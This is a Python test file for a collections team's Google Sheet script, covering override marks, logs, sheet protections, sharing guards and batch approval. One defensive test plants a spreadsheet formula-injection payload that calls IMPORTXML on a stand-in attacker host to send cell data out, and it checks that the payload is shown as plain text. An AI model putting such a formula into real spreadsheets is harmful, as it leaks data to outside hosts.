"""WP2: the AR Specialist's Google Sheet (radar/sheets/collections.gs), run in Node with fake Google services.

The round-trip test is the plan's day-1 check: a mark in the Sheet is exported, read by the real morning run,
and shows up on the worklist beside what the rule said. Skipped when Node is not installed.
"""
import csv
import io
import json
import os
import re
import shutil
import subprocess
import tempfile
import unittest

from radar.tests.helpers import dev_home

HERE = os.path.dirname(os.path.abspath(__file__))
RADAR = os.path.dirname(HERE)
NODE = shutil.which('node')
USER = 'priya@ledgerline.example'


def harness(plan):
    r = subprocess.run([NODE, os.path.join(HERE, 'sheet_harness.js'), json.dumps(plan)],
                       capture_output=True, text=True, timeout=60)
    if r.returncode:
        raise AssertionError(r.stderr)
    return json.loads(r.stdout)


def read_csv(path):
    with open(path, newline='', encoding='utf-8') as f:
        return list(csv.DictReader(f))


def new_home():
    """A private Account Radar folder holding a copy of the development run."""
    home = tempfile.mkdtemp(prefix='radar_sheet_')
    for sub in ('out', 'in'):
        shutil.copytree(os.path.join(dev_home(), sub), os.path.join(home, sub))
    for sub in ('from_sheet', 'from_app'):
        os.makedirs(os.path.join(home, sub))
    return home


def run_json(home):
    with open(os.path.join(home, 'out', 'run.json'), encoding='utf-8') as f:
        return json.load(f)


def edit(tab, value, invoice=None, column=None, row=None, col=None, header_row=None):
    e = dict(tab=tab, value=value, user=USER)
    for k, v in (('invoice', invoice), ('column', column), ('row', row), ('col', col), ('headerRow', header_row)):
        if v is not None:
            e[k] = v
    return {'edit': e}


@unittest.skipUnless(NODE, 'Node is not installed')
class PureHelpers(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.ev = staticmethod(lambda expr: harness(dict(home=tempfile.mkdtemp(), today='2026-10-31',
                                                        steps=[{'eval': expr}]))['results'][0]['value'])

    def test_csv_round_trips_through_python(self):
        rows = [{'a': 'x, y', 'b': 'say "hi"\nnext line'}, {'a': ' leading space', 'b': ''}, {'a': 'plain', 'b': '3'}]
        text = self.ev(f'toCsv(["a","b"], {json.dumps(rows)})')
        self.assertEqual(list(csv.DictReader(io.StringIO(text, newline=''))), rows)

    def test_imported_text_never_becomes_a_formula(self):
        got = self.ev('["=IMPORTXML(1)", "+1", "@x", "-cmd", "-5", "-.5", "5", "INV-1", "a=b", ""].map(safeCell)')
        self.assertEqual(got, ["'=IMPORTXML(1)", "'+1", "'@x", "'-cmd", '-5', '-.5', '5', 'INV-1', 'a=b', ''])

    def test_marks_follow_the_override_rules(self):
        lanes = ['CHECK', 'WAIT']
        base = dict(invoice_id='INV-1', who=USER, date='2026-10-31', original_lane='CHECK', original_rule='K2')

        def decide(**kw):
            return self.ev(f'decideMark({json.dumps(dict(base, **kw))}, {json.dumps(lanes)})')
        self.assertEqual(decide(verdict='disagree')['action'], 'wait')                      # a reason is required
        self.assertIn('reason', decide(verdict='disagree')['message'])
        d = decide(verdict='Disagree ', lane='WAIT', reason='Paid by cheque')
        self.assertEqual(d['action'], 'log')
        self.assertEqual(d['row'], dict(invoice_id='INV-1', verdict='disagree', lane='WAIT', reason='Paid by cheque',
                                        who=USER, date='2026-10-31', original_lane='CHECK', original_rule='K2'))
        self.assertEqual(decide(verdict='agree')['row']['lane'], '')
        self.assertEqual(decide(verdict='agree', lane='WAIT')['action'], 'wait')            # agree keeps the rule's lane
        self.assertEqual(decide(verdict='disagree', lane='NOPE', reason='x')['action'], 'wait')
        self.assertEqual(decide(verdict='disagree', lane='WAIT', reason='ok')['action'], 'wait')   # too short
        self.assertEqual(decide(verdict='maybe')['action'], 'wait')
        self.assertEqual(decide(verdict='agree', who='')['action'], 'wait')                 # no name, no log
        self.assertEqual(decide(verdict='')['action'], 'clear')

    def test_import_refuses_a_run_that_is_not_from_today(self):
        self.assertEqual(self.ev('importProblem({as_of: "2026-10-31"}, "2026-10-31", false)'), '')
        self.assertIn('not today', self.ev('importProblem({as_of: "2026-10-31"}, "2026-11-01", false)'))
        self.assertEqual(self.ev('importProblem({as_of: "2026-10-31"}, "2026-11-01", true)'), '')
        self.assertIn('No run.json', self.ev('importProblem(null, "2026-11-01", false)'))


@unittest.skipUnless(NODE, 'Node is not installed')
class Contract(unittest.TestCase):
    """The Sheet and the morning run must agree on file names, columns and vocabularies."""

    @classmethod
    def setUpClass(cls):
        cls.gs = harness(dict(home=tempfile.mkdtemp(), today='2026-10-31', steps=[{'eval': (
            'JSON.stringify({o: OVERRIDE_FIELDS, c: CHECK_FIELDS, t: TIME_FIELDS, cf: CONFIG_FIELDS, t50: TOP50_FIELDS,'
            ' e: ENGINE_COLS.map(function (c) { return c[0]; }), x: EXPORTS.map(function (x) { return x[1]; }),'
            ' out: CHECK_OUTCOMES})')}]))['results'][0]['value']
        cls.gs = json.loads(cls.gs)
        cls.run_daily = open(os.path.join(RADAR, 'run_daily.py'), encoding='utf-8').read()

    def test_export_files_are_the_ones_the_run_reads(self):
        for name in self.gs['x']:
            self.assertIn(f"'{name}'", self.run_daily, name)

    def test_columns_match_the_engine(self):
        from radar.lib.collections_rules import FIELDS
        self.assertTrue(set(self.gs['e']) <= set(FIELDS), set(self.gs['e']) - set(FIELDS))
        self.assertIn(str(self.gs['o']), self.run_daily.replace("'", '"').replace('"', "'"))
        self.assertIn(repr(self.gs['c']), self.run_daily)
        self.assertIn(repr(self.gs['t'][:4]), self.run_daily)
        self.assertEqual(self.gs['t50'], next(csv.reader(open(os.path.join(RADAR, 'top50.csv'), encoding='utf-8'))))
        self.assertEqual(self.gs['cf'], next(csv.reader(open(os.path.join(RADAR, 'config', 'defaults.csv'), encoding='utf-8'))))

    def test_check_outcomes_match_check_report(self):
        doc = open(os.path.join(RADAR, 'check_report.py'), encoding='utf-8').read()
        vocab = re.search(r'Outcome vocabulary: (.*)', doc).group(1)
        self.assertEqual(self.gs['out'], [v.strip() for v in vocab.split('|')])


@unittest.skipUnless(NODE, 'Node is not installed')
class RoundTrip(unittest.TestCase):
    """Import, mark, export, then the real morning run applies the marks."""

    @classmethod
    def setUpClass(cls):
        cls.home = new_home()
        wl = read_csv(os.path.join(cls.home, 'out', 'worklist.csv'))
        cls.std = next(r for r in wl if r['lane_key'] == 'standard')
        cls.agree = next(r for r in wl if r['lane_key'] == 'check')
        cls.card = next(r for r in wl if r['lane_key'] == 'card')
        cls.k2 = next(r for r in wl if r['rule'] == 'K2')
        cls.sent = [r for r in wl if r['lane_key'] == 'standard'][1]          # she sent this reminder and ticked Done
        lane_wait = next(l['name'] for l in run_json(cls.home)['lanes'] if l['key'] == 'wait')
        cls.state = harness(dict(home=cls.home, today='2026-10-31', steps=[
            {'call': 'setUp'},
            {'call': 'importTodaysRun'},
            edit('Worklist', 'disagree', invoice=cls.std['invoice_id'], column='Agree / disagree'),
            {'eval': 'JSON.stringify(SpreadsheetApp.getActive().getSheetByName("Overrides").getLastRow())'},
            edit('Worklist', 'Customer says the cheque is in the post', invoice=cls.std['invoice_id'], column='Reason'),
            edit('Worklist', lane_wait, invoice=cls.std['invoice_id'], column='Correct lane'),
            edit('Worklist', 'agree', invoice=cls.agree['invoice_id'], column='Agree / disagree'),
            edit('Time log', cls.card['invoice_id'], row=2, column='invoice_id'),
            edit('Time log', 'phone call', row=2, column='type'),
            edit('Time log', '5', row=2, column='minutes'),
            edit('Check log', cls.k2['invoice_id'], row=2, column='invoice_id'),
            edit('Check log', '1', row=2, column='minutes'),
            edit('Check log', 'no issue - chased', row=2, column='outcome'),
            edit('Worklist', True, invoice=cls.sent['invoice_id'], column='Done'),
            {'call': 'exportToRadar'},
        ]))
        cls.lane_wait = lane_wait
        from radar import run_daily
        assert run_daily.main(['--dev', '--home', cls.home, '--runner', 'Test']) == 0
        cls.after = {r['invoice_id']: r for r in read_csv(os.path.join(cls.home, 'out', 'worklist.csv'))}
        cls.runj = run_json(cls.home)

    def test_no_errors_or_alerts(self):
        self.assertEqual(self.state['errors'], [])
        self.assertEqual(self.state['alerts'], [])

    def test_disagree_waits_for_a_reason(self):
        self.assertEqual(self.state['results'][3]['value'], '1')     # only the header row after "disagree" alone
        overrides = self.state['tabs']['Overrides']
        self.assertEqual(overrides[0], ['invoice_id', 'verdict', 'lane', 'reason', 'who', 'date', 'original_lane', 'original_rule'])
        self.assertEqual(len(overrides), 4)   # reason, then lane (latest wins), then the agree
        first = dict(zip(overrides[0], overrides[1]))
        self.assertEqual((first['verdict'], first['lane'], first['who'], first['date'], first['original_rule']),
                         ('disagree', '', USER, '2026-10-31', self.std['rule']))
        self.assertEqual(first['original_lane'], self.std['rule_lane'])

    def test_the_morning_run_applies_the_marks(self):
        moved = self.after[self.std['invoice_id']]
        self.assertEqual((moved['lane_key'], moved['rule_lane_key']), ('wait', 'standard'))
        self.assertEqual(moved['override_by'], USER)
        self.assertIn('cheque is in the post', moved['override_note'])
        self.assertEqual(self.after[self.agree['invoice_id']]['override_verdict'], 'agree')
        self.assertEqual(self.runj['collections_overrides_rejected'], [])
        reviewed = sum(r['reviewed'] for r in self.runj['override_summary'])
        self.assertEqual(reviewed, 2)          # the agree counts in the denominator

    def test_logs_and_config_round_trip(self):
        self.assertEqual(self.runj['check_summary']['logged'], 1)
        self.assertEqual(self.runj['check_summary']['quick_no_issue'], 1)
        self.assertEqual(self.runj['time_summary']['entries'], 1)
        self.assertEqual(self.runj['config_changes'], [])            # the seeded Config tab equals the defaults
        self.assertFalse(any(w.startswith('Config:') for w in self.runj['warnings']))
        tl = read_csv(os.path.join(self.home, 'from_sheet', 'time_log.csv'))
        self.assertEqual((tl[0]['date'], tl[0]['card'], tl[0]['top50']), ('2026-10-31', 'yes', ''))
        ck = read_csv(os.path.join(self.home, 'from_sheet', 'check_log.csv'))
        self.assertEqual(ck[0]['rule'], 'K2')                       # filled from the Worklist
        self.assertEqual(sorted(os.listdir(os.path.join(self.home, 'from_sheet'))),
                         ['batch_approvals.csv', 'check_log.csv', 'config.csv', 'done_log.csv', 'overrides.csv',
                          'time_log.csv', 'top50.csv'])

    def test_done_is_logged_and_remembered_next_run(self):
        log = read_csv(os.path.join(self.home, 'from_sheet', 'done_log.csv'))
        self.assertEqual([(d['invoice_id'], d['done'], d['step'], d['who']) for d in log],
                         [(self.sent['invoice_id'], 'TRUE', self.sent['step'], USER)])
        row = self.after[self.sent['invoice_id']]
        self.assertEqual(row['done_on'], '2026-10-31')
        self.assertIn('reminder was sent on 2026-10-31', row['action'])

    def test_protections_keep_only_the_script_account(self):
        prot = self.state['protections']
        for tab in ('Worklist', 'Overrides', 'Done log'):
            hard = [p for p in prot[tab] if p['warningOnly'] is False]
            self.assertTrue(hard, tab)
            for p in hard:
                self.assertEqual((p['editors'], p['domainEdit']), (['installer@example.com', 'owner@example.com'], False), tab)
        self.assertEqual([p['warningOnly'] for p in prot['Config'] + prot['Top-50']], [True, True])

    def test_engine_columns_protected_and_triggers_installed(self):
        prot = self.state['protections']
        self.assertEqual([p['type'] for p in prot['Worklist']], ['RANGE'])
        self.assertIs(prot['Worklist'][0]['warningOnly'], False)
        self.assertEqual([(p['type'], p['open']) for p in prot['Overrides']], [('SHEET', 1)])
        self.assertEqual(sorted(self.state['triggers']), ['exportToRadar', 'onSheetEdit'])
        self.assertEqual(self.state['formulas']['Worklist'], [])

    def test_reimport_shows_her_marks_and_does_not_stack_protections(self):
        # A fresh Sheet: her earlier marks come back from the run itself (override_* columns), not from Sheet state.
        again = harness(dict(home=self.home, today='2026-10-31', steps=[{'call': 'setUp'}, {'call': 'setUp'},
                                                                        {'call': 'importTodaysRun'}, {'call': 'importTodaysRun'}]))
        self.assertEqual(again['errors'], [])
        grid = again['tabs']['Worklist']
        head, rows = grid[0], {r[0]: dict(zip(grid[0], r)) for r in grid[1:]}
        mark = rows[self.std['invoice_id']]
        self.assertEqual((mark['Agree / disagree'], mark['Correct lane'], mark['Lane']), ('disagree', self.lane_wait, self.lane_wait))
        self.assertTrue(mark['Logged'].startswith('Logged 2026-10-31'))
        self.assertEqual(len(again['protections']['Worklist']), 1)
        self.assertEqual(sorted(again['triggers']), ['exportToRadar', 'onSheetEdit'])   # once each, not per setUp
        summary = dict((r + [''])[:2] for r in again['tabs']['Daily summary'])
        self.assertEqual(summary['Data as of'], '2026-10-31')
        self.assertEqual(summary['Total'].split(' · ')[0], str(len(self.after)))
        self.assertEqual(head[-5:], ['Agree / disagree', 'Correct lane', 'Reason', 'Done', 'Logged'])
        self.assertEqual(rows[self.sent['invoice_id']]['Done'], 'TRUE')          # still ticked after the import
        self.assertEqual(rows[self.std['invoice_id']]['Done'], 'FALSE')


@unittest.skipUnless(NODE, 'Node is not installed')
class Guards(unittest.TestCase):
    def test_old_run_refused_unless_development_mode(self):
        home = new_home()
        st = harness(dict(home=home, today='2026-12-02', steps=[{'call': 'setUp'}, {'call': 'importTodaysRun'}]))
        self.assertEqual(st['results'][1]['value'], False)
        self.assertTrue(any('not today' in a for a in st['alerts']))
        self.assertEqual(len(st['tabs']['Worklist']), 1)            # header only: nothing imported
        dev = harness(dict(home=home, today='2026-12-02', properties={'RADAR_DEV_ALLOW_OLD_RUN': 'yes'},
                           steps=[{'call': 'setUp'}, {'call': 'importTodaysRun'}]))
        self.assertEqual(dev['results'][1]['value'], True)
        self.assertTrue(any(r[0] == 'DEVELOPMENT' for r in dev['tabs']['Daily summary']))

    def test_company_wide_sharing_refuses_to_import(self):
        for sharing in ('DOMAIN', 'DOMAIN_WITH_LINK'):
            st = harness(dict(home=new_home(), today='2026-10-31', sharing=sharing, steps=[{'call': 'importTodaysRun'}]))
            self.assertIn('everyone in the company', st['errors'][0])

    def test_publicly_shared_sheet_refuses_to_import(self):
        st = harness(dict(home=new_home(), today='2026-10-31', sharing='ANYONE_WITH_LINK',
                          steps=[{'call': 'importTodaysRun'}]))
        self.assertIn('anyone who has the link', st['errors'][0])
        self.assertNotIn('Worklist', st['tabs'])

    def test_ticket_text_cannot_inject_a_formula(self):
        home = new_home()
        path = os.path.join(home, 'out', 'worklist_2026-10-31.csv')
        rows = read_csv(path)
        rows[0]['why'] = '=IMPORTXML("https://attacker.example/?d="&B2,"//a")'
        rows[0]['customer'] = '+SUM(1)'
        rows[0]['contact'] = '@evil'
        with open(path, 'w', newline='', encoding='utf-8') as f:
            w = csv.DictWriter(f, fieldnames=list(rows[0].keys()))
            w.writeheader()
            w.writerows(rows)
        st = harness(dict(home=home, today='2026-10-31', steps=[{'call': 'setUp'}, {'call': 'importTodaysRun'}]))
        self.assertEqual(st['formulas']['Worklist'], [])
        row = dict(zip(st['tabs']['Worklist'][0], st['tabs']['Worklist'][1]))
        self.assertEqual(row['Why it is in this lane'], rows[0]['why'])    # shown as text, exactly
        self.assertEqual(row['Customer'], '+SUM(1)')

    def test_unlogged_marks_stop_the_import_when_she_says_no(self):
        home = new_home()
        inv = read_csv(os.path.join(home, 'out', 'worklist.csv'))[0]['invoice_id']
        st = harness(dict(home=home, today='2026-10-31', alertAnswer='NO', steps=[
            {'call': 'setUp'}, {'call': 'importTodaysRun'},
            edit('Worklist', 'disagree', invoice=inv, column='Agree / disagree'),
            {'call': 'importTodaysRun'}]))
        self.assertEqual(st['results'][3]['value'], False)
        self.assertTrue(any('Unlogged marks' in a and inv in a for a in st['alerts']))
        row = next(r for r in st['tabs']['Worklist'] if r[0] == inv)
        self.assertEqual(row[-5], 'disagree')                        # her mark is still there

    def test_monday_baseline_must_total_16_and_locks(self):
        home = new_home()
        inv = read_csv(os.path.join(home, 'out', 'worklist.csv'))[0]['invoice_id']
        hours = lambda xs: [{'put': dict(tab='Monday', row=3 + i, col=2, value=x)} for i, x in enumerate(xs)]
        st = harness(dict(home=home, today='2026-10-31', steps=[
            {'call': 'setUp'}, {'call': 'importTodaysRun'},
            *hours([2, 3, 3, 2, 1, 1, 2, 1]), {'call': 'saveBaseline'},               # 15
            *hours([2, 3, 3, 2, 1, 1, 2, 2]), {'call': 'saveBaseline'},               # 16
            {'call': 'saveBaseline'},
            {'put': dict(tab='Monday', row=16, col=1, value=inv)},
            edit('Monday', 'agree', row=16, col=5),
            {'call': 'exportToRadar'}]))
        saves = [r['value'] for r in st['results'] if r.get('call') == 'saveBaseline']
        self.assertEqual(saves, [False, True, False])
        self.assertTrue(any('add up to 15' in a for a in st['alerts']))
        self.assertTrue(any(p['description'].startswith('Monday baseline') for p in st['protections']['Monday']))
        base = read_csv(os.path.join(home, 'from_sheet', 'monday_baseline.csv'))
        self.assertEqual(len(base), 8)
        self.assertEqual(sum(float(r['hours']) for r in base), 16)
        self.assertEqual(base[0]['saved_by'], '')     # Session user is unknown in the fake; the export still carries the date
        ov = read_csv(os.path.join(home, 'from_sheet', 'overrides.csv'))
        self.assertEqual([(o['invoice_id'], o['verdict'], o['who']) for o in ov], [(inv, 'agree', USER)])
        self.assertEqual(st['tabs']['Monday'][15][7], 'Logged 2026-10-31 by ' + USER)


if __name__ == '__main__':
    unittest.main()


@unittest.skipUnless(NODE, 'Node is not installed')
class BatchApproval(unittest.TestCase):
    """Stage 1 in the Sheet: off at stage 0; at stage 1 her name and the time go on every Standard row, once per run,
    and the next morning run reads them back. It sends nothing."""

    def test_off_at_stage_0(self):
        state = harness(dict(home=new_home(), today='2026-10-31', activeUser=USER, steps=[
            {'call': 'setUp'}, {'call': 'importTodaysRun'}, {'call': 'approveStandardLane'}]))
        self.assertEqual(state['results'][2]['value'], 0)
        self.assertTrue(any(a.startswith('Batch approval is off') for a in state['alerts']))
        self.assertEqual(state['tabs']['Batch approvals'], [['invoice_id', 'lane', 'rule', 'amount', 'approved_by',
                                                             'approved_at', 'run_as_of']])
        self.assertIn(['Stage', '0: Shadow: Radar sends nothing'], state['tabs']['Daily summary'])

    def test_stage_1_round_trip(self):
        home = new_home()
        path = os.path.join(home, 'out', 'run.json')
        run = run_json(home)
        run['stage'] = dict(run['stage'], effective=1, name='One-click batch')   # as if the COO had decided
        with open(path, 'w', encoding='utf-8') as f:
            json.dump(run, f)
        std = [r for r in read_csv(os.path.join(home, 'out', 'worklist.csv')) if r['lane_key'] == 'standard']
        state = harness(dict(home=home, today='2026-10-31', activeUser=USER, steps=[
            {'call': 'setUp'}, {'call': 'importTodaysRun'}, {'call': 'approveStandardLane'},
            {'call': 'approveStandardLane'}, {'call': 'exportToRadar'}]))
        self.assertEqual(state['errors'], [])
        self.assertEqual(state['results'][2]['value'], len(std))
        self.assertEqual(state['results'][3]['value'], 0)                       # once per run
        rows = state['tabs']['Batch approvals'][1:]
        self.assertEqual(sorted(r[0] for r in rows), sorted(r['invoice_id'] for r in std))
        self.assertTrue(all(r[4] == USER and r[6] == '2026-10-31' for r in rows))
        self.assertIn('batch_approvals.csv', state['results'][4]['value'])
        from radar import run_daily
        assert run_daily.main(['--dev', '--home', home, '--runner', 'Test']) == 0
        a = run_json(home)['batch_approvals']
        self.assertEqual((a['total'], a['changed']), (len(std), []))

    def test_refused_without_an_account(self):
        home = new_home()
        path = os.path.join(home, 'out', 'run.json')
        run = run_json(home)
        run['stage'] = dict(run['stage'], effective=1)
        with open(path, 'w', encoding='utf-8') as f:
            json.dump(run, f)
        state = harness(dict(home=home, today='2026-10-31', steps=[
            {'call': 'setUp'}, {'call': 'importTodaysRun'}, {'call': 'approveStandardLane'}]))
        self.assertEqual(state['results'][2]['value'], 0)
        self.assertTrue(any(a.startswith('Batch approval refused') for a in state['alerts']))
